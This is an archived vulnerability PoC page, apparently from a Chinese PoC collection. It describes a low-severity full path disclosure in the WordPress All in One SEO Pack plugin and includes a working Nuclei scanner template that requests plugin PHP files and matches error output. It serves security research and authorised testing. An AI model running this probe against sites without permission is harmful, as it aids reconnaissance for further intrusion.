---
title: 'wp-all-in-one-seo-pack-fpd: WordPress All in One SEO Pack - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress All in One SEO Pack
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-all-in-one-seo-pack-fpd.yaml
biupoc_url: https://poc.biu.life/ti/Kmj8-a3SkueJRzp0lsrWomy1o020R4Gr0MFPwVAwhFvhZOsDfd5Yowe6ui-wJyZsyiwWEU9dh8UupSI_X0t_ruz7zulgxwMS8JYj_E2aqu-Tt4MfBd2Gxfc3zP0_5pyGg7Jb
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-all-in-one-seo-pack-fpd.yaml
- https://s4e.io/tools/wordpress-all-in-one-seo-pack-full-path-disclosure-scanner
- https://cve.imfht.com/poc_detail/ef2c728f150e67390f29ce0e3d433213eb787423
- https://github.com/terrying/my-blog/blob/main/data/blog/nuclei-poc-2026-01-12.mdx
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
---

# wp-all-in-one-seo-pack-fpd: WordPress All in One SEO Pack - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Kmj8-a3SkueJRzp0lsrWomy1o020R4Gr0MFPwVAwhFvhZOsDfd5Yowe6ui-wJyZsyiwWEU9dh8UupSI_X0t_ruz7zulgxwMS8JYj_E2aqu-Tt4MfBd2Gxfc3zP0_5pyGg7Jb) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress All in One SEO Pack
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

All in One SEO Pack for WordPress contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-all-in-one-seo-pack-fpd

info:
  name: WordPress All in One SEO Pack - Full Path Disclosure
  author: theamanrawat,DhiyaneshDk
  severity: low
  description: |
    All in One SEO Pack for WordPress contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain server file paths, aiding in further exploitation of the website.
  reference:
    - https://wordpress.org/plugins/all-in-one-seo-pack/
  metadata:
    verified: true
    max-requests: 1
    public-www: "/wp-content/plugins/all-in-one-seo-pack/"
  tags: debug,wordpress,wp,wp-plugin,all-in-one-seo-pack,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/all-in-one-seo-pack/vendor/woocommerce/action-scheduler/classes/ActionScheduler_AdminView.php"
      - "{{BaseURL}}/wp-content/plugins/all-in-one-seo-pack/vendor/woocommerce/action-scheduler/classes/ActionScheduler_ListTable.php"
      - "{{BaseURL}}/wp-content/plugins/all-in-one-seo-pack/vendor/woocommerce/action-scheduler/classes/abstracts/ActionScheduler_Abstract_QueueRunner.php"
      - "{{BaseURL}}/wp-content/plugins/all-in-one-seo-pack/vendor/woocommerce/action-scheduler/classes/abstracts/ActionScheduler_Store.php"
      - "{{BaseURL}}/wp-content/plugins/all-in-one-seo-pack/vendor/woocommerce/action-scheduler/classes/abstracts/ActionScheduler_Abstract_ListTable.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "all-in-one-seo-pack")'
        condition: and
# digest: 490a004630440220033f57ef8463f9353d24a1237e84c202e55ea2a9a46e414bfd7e76b038dbef55022026c43769ca77402bafb5ea093939661ff752eb59111906d2559de34cb27c9e3b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-all-in-one-seo-pack-fpd-wordpress-all-in-one-seo-pack-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-all-in-one-seo-pack-fpd-wordpress-all-in-one-seo-pack-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-all-in-one-seo-pack-fpd.yaml
- https://s4e.io/tools/wordpress-all-in-one-seo-pack-full-path-disclosure-scanner
- https://cve.imfht.com/poc_detail/ef2c728f150e67390f29ce0e3d433213eb787423
- https://github.com/terrying/my-blog/blob/main/data/blog/nuclei-poc-2026-01-12.mdx
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
